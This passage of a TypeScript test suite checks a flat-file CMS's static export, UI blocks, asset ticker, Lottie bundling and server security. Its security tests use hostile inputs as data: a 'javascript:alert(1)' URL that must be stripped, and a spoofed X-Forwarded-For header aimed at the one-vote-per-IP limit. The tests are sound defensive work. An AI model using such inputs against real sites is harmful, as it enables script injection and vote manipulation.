    assert.equal((postHtml.match(/\/api\/media\/file\//g) || []).length, 0, 'All workspace media URLs must be rewritten to relative assets/media paths');
    assert.ok(!postHtml.includes('javascript:alert(1)'), 'Poll backgroundImageUrl must strip javascript: URLs');
    assert.ok(css.includes('.vsl-cta-shadow-medium'), 'Missing CTA medium shadow CSS must be included');
    assert.ok(css.includes('.vsl-st-size-normal'), 'Missing stock ticker normal size CSS must be included');
    assert.ok(css.includes('.vsl-callout'), 'Core callout CSS must be included');
    assert.ok(css.includes('.vsl-ec-modal-backdrop'), 'Expandable card modal CSS must be included');
    assert.ok(js.includes('data-vsl-pin3d'), 'Pin 3D interactive tilt runtime must be emitted');
    assert.ok(js.includes('data-vsl-countup'), 'Metric card animated count-up runtime must be emitted');
    assert.ok(js.includes('vsl-ec-modal-backdrop'), 'Expandable card modal runtime must be emitted');

    // Non-block entries with stale blocks must NOT trigger block CSS/JS bloat
    const leanState = cms.getState();
    leanState.posts = [
      {
        ...leanState.posts[0],
        editorMode: 'markdown',
        contentMarkdown: '# Lean Post\n\nPlain text only.',
        blocks: [{ id: 'stale-blk', type: 'disintegrating_gallery', data: {} }, { id: 'stale-pin', type: 'pin_3d', data: {} }],
      },
    ];
    leanState.pages = [];
    const leanManifest = analyzeExportFeatures(leanState);
    assert.equal(leanManifest.hasDisintegratingGallery, false, 'Markdown entry must ignore stale blocks during tree-shaking');
    assert.equal(leanManifest.hasPin3d, false, 'Markdown entry must ignore stale pin_3d blocks');

    // Single HTML export omits hidden/draft entries and embeds self-contained CSS
    const archiveState = cms.getState();
    archiveState.posts[0].status = 'published';
    archiveState.posts[0].hidden = true;
    const singleHtml = exportAsSingleHtml(archiveState);
    assert.ok(!singleHtml.includes(archiveState.posts[0].title), 'Hidden post must be omitted from single HTML archive');
    assert.ok(singleHtml.includes('<style>'), 'Single HTML archive must inline stylesheet for offline use');
    assert.ok(!singleHtml.includes('href="assets/style.css"'), 'Single HTML archive must not rely on external stylesheet link');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Live server Save/Rewrite/Preview sync and security PoC hardening (workspace auth, poll XFF anti-spoof, strict preview CSP)', async () => {
  const { startVerselioServer } = await import('./verselioServer');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-sec-sync-'));
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    srv = await startVerselioServer({
      port: 0,
      host: '127.0.0.1',
      dataDir: tmpDir,
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });
    const base = `http://127.0.0.1:${srv.port}`;

    // 1. Claim admin vault
    const setupRes = await fetch(`${base}/api/auth/setup`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'admin', password: 'Verselio#2026!AuditPassword' }),
    });
    assert.equal(setupRes.status, 200);
    const { token } = (await setupRes.json()) as { token: string };
    const authHeaders = { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` };

    // 2. Security PoC: Unauthenticated workspace creation & switching are rejected while admin session is active
    const unauthCreate = await fetch(`${base}/api/workspaces`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ name: 'Rogue Workspace' }),
    });
    assert.equal(unauthCreate.status, 401, 'Unauthenticated workspace creation must be rejected during active admin session');

    const wsList = (await (await fetch(`${base}/api/workspaces`)).json()) as { activeWorkspaceId: string };
    const unauthSelect = await fetch(`${base}/api/workspaces/select`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ workspaceId: wsList.activeWorkspaceId }),
    });
    assert.equal(unauthSelect.status, 401, 'Unauthenticated workspace switch must be rejected during active admin session');

    // Admin session remains valid after rejected unauthenticated requests
    const stateRes = await fetch(`${base}/api/cms/state`, { headers: authHeaders });
    assert.equal(stateRes.status, 200);
    const cmsState = (await stateRes.json()) as import('../src/types/cms').CmsStateBundle;

    // 3. Hide store and disable search, then save & rewrite a post and verify /site-preview sync + strict CSP
    const hideSettingsRes = await fetch(`${base}/api/collections/siteSettings`, {
      method: 'PUT',
      headers: authHeaders,
      body: JSON.stringify({
        ...cmsState.siteSettings,
        storeHidden: true,
        searchEnabled: false,
      }),
    });
    assert.equal(hideSettingsRes.status, 200);

    const targetPost = cmsState.posts[0];
    const initialRevCount = targetPost.revisions.length;
    const uniqueMarker = `FreshBuildMarker-${Date.now()}`;
    const updateRes1 = await fetch(`${base}/api/posts/${targetPost.id}`, {
      method: 'PUT',
      headers: authHeaders,
      body: JSON.stringify({
        ...targetPost,
        status: 'published',
        hidden: false,
        editorMode: 'blocks',
        blocks: [{ id: 'blk-sync-1', type: 'paragraph', data: { text: uniqueMarker } }],
        revisionNote: 'Save & Publish test',
      }),
    });
    assert.equal(updateRes1.status, 200);
    const updated1 = (await updateRes1.json()) as { post: import('../src/types/cms').PostEntry };
    assert.equal(updated1.post.revisions.length, initialRevCount + 1, 'Save & Publish must append a revision');

    // Second consecutive Rewrite & Validate with same content must STILL create a new revision
    const updateRes2 = await fetch(`${base}/api/posts/${targetPost.id}`, {
      method: 'PUT',
      headers: authHeaders,
      body: JSON.stringify({
        ...updated1.post,
        revisionNote: 'Pre-commit rewrite & validation (normalize-headings)',
      }),
    });
    assert.equal(updateRes2.status, 200);
    const updated2 = (await updateRes2.json()) as { post: import('../src/types/cms').PostEntry };
    assert.equal(updated2.post.revisions.length, initialRevCount + 2, 'Rewrite & Validate must always create a new revision');

    // Parallel preview requests succeed without rebuild-loop corruption and serve strict CSP
    const postPreviewUrl = `${base}/site-preview/posts/${updated2.post.slug}.html`;
    const [p1, p2, p3, idxRes] = await Promise.all([
      fetch(postPreviewUrl),
      fetch(postPreviewUrl),
      fetch(postPreviewUrl),
      fetch(`${base}/site-preview/index.html`),
    ]);
    assert.equal(p1.status, 200);
    assert.equal(p2.status, 200);
    assert.equal(p3.status, 200);
    assert.equal(idxRes.status, 200);
    const cspHeader = p1.headers.get('content-security-policy') || '';
    assert.ok(cspHeader.includes("script-src 'self'"), 'Preview CSP must enforce script-src self');
    assert.ok(!cspHeader.includes("script-src 'self' 'unsafe-inline'"), 'Preview CSP must NOT permit unsafe-inline scripts');
    const previewHtml = await p1.text();
    assert.ok(previewHtml.includes(uniqueMarker), 'Preview HTML must immediately display freshly saved post content');

    // 4. Security PoC: Poll voting ignores attacker-prepended X-Forwarded-For spoof values behind the 1-hop reverse proxy
    const vote1 = await fetch(`${base}/api/polls/sec-audit-poll/vote`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Forwarded-For': '198.51.100.10' },
      body: JSON.stringify({ optionId: 'opt-1', question: 'Test?', options: [{ id: 'opt-1', label: 'A' }, { id: 'opt-2', label: 'B' }] }),
    });
    assert.equal(vote1.status, 200);

    const vote2Spoofed = await fetch(`${base}/api/polls/sec-audit-poll/vote`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Forwarded-For': '203.0.113.77, 198.51.100.10' },
      body: JSON.stringify({ optionId: 'opt-2' }),
    });
    assert.equal(vote2Spoofed.status, 409, 'Spoofed leftmost X-Forwarded-For value must NOT bypass one-vote-per-IP enforcement');
  } finally {
    if (srv) await srv.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Follow-up 10-item suite: Pamelys Bubble, Linked UI Blocks, Media Library Lottie, Draggable Timeline, XPR Crypto vs Bank Ticker, and Split-Flap Countdown', async () => {
  const {
    normalizeBubbleAnimationConfig,
    normalizeCardStackConfig,
    normalizeSplitButtonConfig,
    normalizeAnnouncementBarConfig,
    normalizeExpandableCardConfig,
    normalizeLottieBlockConfig,
    normalizeCountdownBlockConfig,
    renderBubbleAnimationStaticHtml,
    renderCardStackStaticHtml,
    renderSplitButtonStaticHtml,
    renderAnnouncementBarStaticHtml,
    renderExpandableCardStaticHtml,
    renderCountdownBlockStaticHtml,
  } = await import('../src/utils/uiArcBlocks');
  const { buildUiArcStaticCss, buildUiArcStaticJs } = await import(
    '../src/utils/uiArcExportAssets'
  );
  const {
    searchInstrumentCatalog,
    normalizeAssetTickerConfig,
    getAssetHistorySeries,
    formatAssetPriceUsd,
    resolveCatalogCoinGeckoId,
    MIC_DIRECTORY,
  } = await import('../src/utils/assetTicker');
  const {
    computeTimelineMsFromPointer,
    updateKeyframeTimeInLayer,
    sortLayerKeyframes,
  } = await import('../src/utils/animatorTimeline');
  const {
    isValidLottieJsonObject,
    SAMPLE_LOTTIE_ORBIT_JSON,
  } = await import('../src/utils/lottieRenderer');
  const { computeMediaStorageBreakdown } = await import('../src/utils/mediaUsage');

  const fullFlags = {
    splitButton: true,
    floatingButtons: true,
    expandableCard: true,
    bubbleAnimation: true,
    lottie: true,
    iconShowcase: true,
    announcementBar: true,
    countdown: true,
    metricCard: true,
    imageCompare: true,
    cardStack: true,
    megaMenuMorph: false,
    themeSwitchAnimation: 'none' as const,
    themeSwitchDurationMs: 520,
  };
  const uiArcCss = buildUiArcStaticCss(fullFlags);
  const uiArcJs = buildUiArcStaticJs(fullFlags);

  // 1. Floating Little Bubble: ONLY the Pamelys bubble animation (no pricing cards/plans)
  const bubbleHtml = renderBubbleAnimationStaticHtml(normalizeBubbleAnimationConfig({}));
  assert.ok(bubbleHtml.includes('vsl-pam-svg'), 'Bubble block must render the animated little bubble SVG');
  assert.ok(bubbleHtml.includes('vsl-pam-pupil'), 'Bubble must include pointer-tracking eyes');
  assert.ok(!/tarif|starter|pricing|€\/mo|\$\/mo|pro plan/i.test(bubbleHtml), 'Bubble block must NOT render pricing plans or plan cards');

  // 2. Split Button: dropdown choices link to URLs or #anchors
  const splitCfg = normalizeSplitButtonConfig({
    primaryLabel: 'Publish Now',
    primaryUrl: '#publish-section',
    selectionMode: 'navigate',
    options: [
      { id: 's1', label: 'Open Docs', url: 'https://verselio.app/docs', openInNewTab: true },
      { id: 's2', label: 'Jump to Pricing', url: '#pricing' },
    ],
  });
  const splitHtml = renderSplitButtonStaticHtml(splitCfg);
  assert.ok(splitHtml.includes('href="https://verselio.app/docs"') && splitHtml.includes('target="_blank"'), 'Split button choice must render external link in new tab');
  assert.ok(splitHtml.includes('href="#pricing"'), 'Split button choice must support #anchor links');
  assert.ok(splitHtml.includes('data-select-mode="navigate"'), 'Split button must expose selection mode');

  // 3. Interactive Card Deck: valid existing images + clickable title links
  const cardCfg = normalizeCardStackConfig({});
  assert.ok(
    cardCfg.cards.every((c) => Boolean(c.imageUrl) && !(c.imageUrl || '').includes('hero-arch.jpg')),
    'Card deck defaults must use real existing image assets'
  );
  const legacyCardCfg = normalizeCardStackConfig({
    cards: [{ id: 'c-legacy', title: 'Legacy', excerpt: 'Card excerpt', imageUrl: '/src/assets/images/hero-arch.jpg', ctaUrl: '#legacy' }],
  });
  assert.equal(
    legacyCardCfg.cards[0].imageUrl,
    '/src/assets/images/hero_architecture_studio_1796979379396.jpg',
    'Legacy broken hero-arch.jpg URL must remap to existing asset'
  );
  const cardHtml = renderCardStackStaticHtml(cardCfg);
  assert.ok(cardHtml.includes('vsl-cs-title-link'), 'Interactive card deck titles must be clickable links');
  assert.ok(cardHtml.includes('href="#'), 'Card deck title links must preserve URL/anchor destinations');
  assert.ok(uiArcCss.includes('.vsl-cs-title-link'), 'Static CSS must style clickable card deck title links');

  // 4. Announcement Bar & Expandable Cards: forward to link or #anchor
  const annHtml = renderAnnouncementBarStaticHtml(
    normalizeAnnouncementBarConfig({
      badge: 'NEW',
      messages: ['Release ready'],
      ctaLabel: 'See Details',
      ctaUrl: '#changelog',
      ctaOpenInNewTab: false,
    })
  );
  assert.ok(annHtml.includes('href="#changelog"') && annHtml.includes('vsl-ab-cta'), 'Announcement CTA must forward to link or anchor');

  const expHtml = renderExpandableCardStaticHtml(
    normalizeExpandableCardConfig({
      items: [
        {
          id: 'e1',
          title: 'Editorial Engine',
          subtitle: 'Flat-file CMS',
          summary: 'Fast static builds.',
          expandedContent: 'Detailed architecture overview.',
          ctaLabel: 'Jump to Engine',
          ctaUrl: '#engine-section',
          ctaOpenInNewTab: false,
        },
      ],
    })
  );
  assert.ok(expHtml.includes('vsl-ec-title-link') && expHtml.includes('href="#engine-section"'), 'Expandable card title and CTA must forward to link or anchor');

  // 5. Animator draggable timeline math helpers
  assert.equal(computeTimelineMsFromPointer(150, 100, 200, 2000, 10), 500, '25% across 2000ms track must snap to 500ms');
  assert.equal(computeTimelineMsFromPointer(50, 100, 200, 2000, 10), 0, 'Pointer left of track must clamp to 0ms');
  assert.equal(computeTimelineMsFromPointer(400, 100, 200, 2000, 10), 2000, 'Pointer right of track must clamp to durationMs');
  const movedKfs = updateKeyframeTimeInLayer(
    [{ timeMs: 0 }, { timeMs: 1000 }, { timeMs: 2000 }],
    1,
    1750,
    2000
  );
  assert.equal(movedKfs[1].timeMs, 1750, 'updateKeyframeTimeInLayer must update target keyframe timeMs');
  const sortedKfs = sortLayerKeyframes([{ timeMs: 1800 }, { timeMs: 200 }, { timeMs: 900 }]);
  assert.deepEqual(
    sortedKfs.map((k) => k.timeMs),
    [200, 900, 1800],
    'sortLayerKeyframes must sort ascending by timeMs'
  );

  // 6. Asset Ticker: Crypto vs Bank separation & XPR exact resolution (NEVER XCRY)
  assert.equal(
    MIC_DIRECTORY.some((m) => m.mic === 'XCRY'),
    false,
    'Bank MIC directory must NOT contain fake XCRY exchange code'
  );
  const xprMatches = searchInstrumentCatalog('XPR', 'crypto');
  assert.ok(xprMatches.length > 0, 'Searching XPR in crypto must return XPR Network');
  assert.equal(xprMatches[0].symbol, 'XPR', 'Top match for XPR must be XPR');
  assert.equal(xprMatches[0].category, 'crypto', 'XPR must be classified as crypto');
  assert.equal(xprMatches[0].mic, '', 'Crypto token XPR must NOT have a bank MIC like XCRY');
  assert.equal(xprMatches[0].coingeckoId, 'proton', 'XPR must map to CoinGecko id "proton"');
  assert.equal(resolveCatalogCoinGeckoId('XPR'), 'proton');
  assert.ok(xprMatches[0].priceUsd < 0.05 && xprMatches[0].priceUsd > 0, 'XPR price must be sub-cent accurate');
  assert.ok(formatAssetPriceUsd(0.0042).startsWith('$0.0042'), 'Sub-cent crypto prices must keep high decimal precision');
  const xprSeries7d = getAssetHistorySeries(xprMatches[0], '7D');
  assert.ok(xprSeries7d.values.length >= 10, 'XPR 7D historical series must have enough points for smooth chart');
  assert.ok(
    xprSeries7d.values.every((v) => v > 0 && v < 0.1),
    'XPR historical series must stay on the XPR sub-cent scale (not BTC/stock scale)'
  );
  const normalizedXpr = normalizeAssetTickerConfig({
    assets: [{ ...xprMatches[0], mic: 'XCRY' }],
  });
  assert.equal(normalizedXpr.assets[0].mic, '', 'normalizeAssetTickerConfig must strip legacy XCRY from crypto tokens');

  // 7. Airport Solari Split-Flap Countdown
  const cdHtml = renderCountdownBlockStaticHtml(
    normalizeCountdownBlockConfig({ heading: 'Flight Departure', showSeconds: true })
  );
  assert.ok(cdHtml.includes('vsl-sf-board') && cdHtml.includes('vsl-sf-digit'), 'Countdown must render airport split-flap digit board');
  assert.ok(cdHtml.includes('vsl-sf-flap-top') && cdHtml.includes('vsl-sf-flap-bottom'), 'Each split-flap digit must include top and bottom mechanical flaps');
  assert.ok(uiArcCss.includes('vslSfFlipTop'), 'Static CSS must include 3D split-flap keyframe animations');
  assert.ok(uiArcJs.includes('is-flipping'), 'Static JS must drive per-digit split-flap flip transitions');

  // 8. Media Library Lottie upload, usage meter, and static export bundling
  assert.equal(isValidLottieJsonObject(SAMPLE_LOTTIE_ORBIT_JSON).valid, true, 'Sample Lottie JSON must pass Lottie structure validation');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-followup-10-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const lottieBytes = Buffer.from(JSON.stringify(SAMPLE_LOTTIE_ORBIT_JSON), 'utf8');
    const saved = store.saveUploadedMedia('orbit-badge.json', lottieBytes.toString('base64'));
    assert.ok(saved.url.startsWith('/api/media/file/'), 'Uploaded Lottie must have a valid served media URL');

    const mediaItemId = `med-lottie-test-${Date.now()}`;
    store.updateState((s) => {
      s.media.push({
        id: mediaItemId,
        filename: 'orbit-badge.json',
        title: 'Orbit Badge Animation',
        url: saved.url,
        kind: 'lottie',
        mimeType: 'application/json',
        sizeBytes: saved.sizeBytes,
        compressedBytes: saved.sizeBytes,
        category: 'Motion',
        tags: ['lottie'],
        alt: 'Orbital Lottie',
        caption: 'Orbital pulse Lottie animation',
        uploadedAt: new Date().toISOString(),
      });
    });

    const state = store.getState();
    const usage = computeMediaStorageBreakdown(state.media);
    const lottieSeg = usage.segments.find((s) => s.id === 'lottie');
    assert.ok(lottieSeg && lottieSeg.count >= 2, 'Usage meter must include dedicated Lottie segment counting seeded + uploaded Lottie files');

    // Add a page using Media Library Lottie + XPR Asset Ticker + Airport Split-Flap Countdown + Pamelys Bubble
    const lottieCfg = normalizeLottieBlockConfig({
      sourceMode: 'media',
      mediaId: mediaItemId,
      mediaTitle: 'Orbit Badge Animation',
      srcUrl: saved.url,
    });
    state.pages.push({
      ...state.pages[0],
      id: 'pg-followup-10',
      title: 'Followup Showcase',
      slug: 'followup-showcase',
      status: 'published',
      hidden: false,
      is404: false,
      template: 'default',
      editorMode: 'blocks',
      blocks: [
        { id: 'b-bub', type: 'bubble_animation', data: { bubbleAnimation: normalizeBubbleAnimationConfig({}) } },
        { id: 'b-lot', type: 'lottie', data: { lottieBlock: lottieCfg } },
        { id: 'b-cd', type: 'countdown', data: { countdownBlock: normalizeCountdownBlockConfig({ heading: 'Gate A12' }) } },
        { id: 'b-tkr', type: 'asset_ticker', data: { assetTicker: normalizeAssetTickerConfig({ assets: [xprMatches[0]] }) } },
      ],
      seo: { metaTitle: 'Showcase', metaDescription: '', ogImage: '', canonicalUrl: '', focusKeyword: '', noIndex: false },
      revisions: [],
      updatedAt: new Date().toISOString(),
    });

    const build = await buildStaticSiteZip(state, path.join(tmpDir, 'public'));
    const zip = await JSZip.loadAsync(build.zipBuffer);
    const pageHtml = build.files['followup-showcase.html'] || '';
    assert.ok(pageHtml.includes('vsl-pam-svg'), 'Exported page must include Pamelys bubble animation');
    assert.ok(pageHtml.includes('vsl-sf-board'), 'Exported page must include airport split-flap countdown');
    assert.ok(pageHtml.includes('XPR') && pageHtml.includes('CRYPTO') && !pageHtml.includes('XCRY'), 'Exported page must show XPR as CRYPTO and never XCRY');
    assert.ok(
      Object.keys(zip.files).some((k) => k.startsWith('assets/media/') && k.endsWith('.json')),
      'Static export ZIP must bundle uploaded Media Library Lottie JSON file into assets/media/'
    );
    assert.ok(
      pageHtml.includes('data-src="assets/media/') && pageHtml.includes('data-vsl-lottie="true"'),
      'Lottie block in exported page must reference the bundled Media Library Lottie JSON'
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});









